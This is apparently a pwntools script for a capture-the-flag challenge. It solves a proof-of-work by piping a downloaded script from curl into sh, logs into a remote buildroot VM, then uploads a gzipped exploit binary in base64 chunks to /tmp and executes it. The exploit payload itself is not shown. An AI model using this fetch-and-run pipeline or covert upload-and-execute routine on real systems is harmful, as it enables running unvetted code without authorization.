#!/usr/bin/env python3
from pwn import *
import base64
import time
import subprocess
import re
import sys

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    match = re.search(r'curl -sSfL https://pwn.red/pow \| sh -s (.+)', challenge)
    if not match:
        print(f"[-] Cannot parse PoW: {challenge}")
        return None
    pow_args = match.group(1)
    print(f"[*] Solving PoW...")
    try:
        result = subprocess.run(
            f"curl -sSfL https://pwn.red/pow | sh -s {pow_args}",
            shell=True, capture_output=True, timeout=120
        )
        solution = result.stdout.decode().strip()
        print(f"[*] PoW solved")
        return solution
    except Exception as e:
        print(f"[-] PoW failed: {e}")
        return None

def upload_and_run(io, exploit_file):
    with open(exploit_file, "rb") as f:
        exploit_data = f.read()

    b64_data = base64.b64encode(exploit_data).decode()
    print(f"[*] Uploading {exploit_file}: {len(exploit_data)} bytes")

    io.sendline(b"rm -f /tmp/e.gz.b64 /tmp/e.gz /tmp/e")
    time.sleep(0.2)

    chunk_size = 500
    chunks = [b64_data[i:i+chunk_size] for i in range(0, len(b64_data), chunk_size)]

    for i, chunk in enumerate(chunks):
        io.sendline(f"echo -n '{chunk}' >> /tmp/e.gz.b64".encode())
        time.sleep(0.08)
        if (i+1) % 200 == 0:
            print(f"[*] {i+1}/{len(chunks)}")

    time.sleep(1)
    io.sendline(b"base64 -d /tmp/e.gz.b64 > /tmp/e.gz && gunzip -f /tmp/e.gz && chmod +x /tmp/e")
    time.sleep(2)

    io.sendline(b"ls -la /tmp/e")
    time.sleep(0.5)
    try:
        print(io.recv(timeout=1).decode(errors='ignore'))
    except: pass

    print("[*] Running exploit...")
    io.sendline(b"/tmp/e")

def main():
    # Choose exploit: debug, smart, or final2
    exploit = sys.argv[1] if len(sys.argv) > 1 else "solve_debug.gz"
    print(f"[*] Using exploit: {exploit}")

    io = remote(HOST, PORT)

    data = io.recvuntil(b"solution:", timeout=60).decode()
    print("[*] Got PoW")

    solution = solve_pow(data)
    if not solution:
        io.close()
        return

    io.sendline(solution.encode())
    print("[*] Waiting for boot...")

    io.recvuntil(b"buildroot login:", timeout=120)
    print("[*] Logging in...")
    io.sendline(b"ctf")
    time.sleep(3)
    try: io.recv(timeout=1)
    except: pass

    upload_and_run(io, exploit)
    io.interactive()

if __name__ == "__main__":
    main()
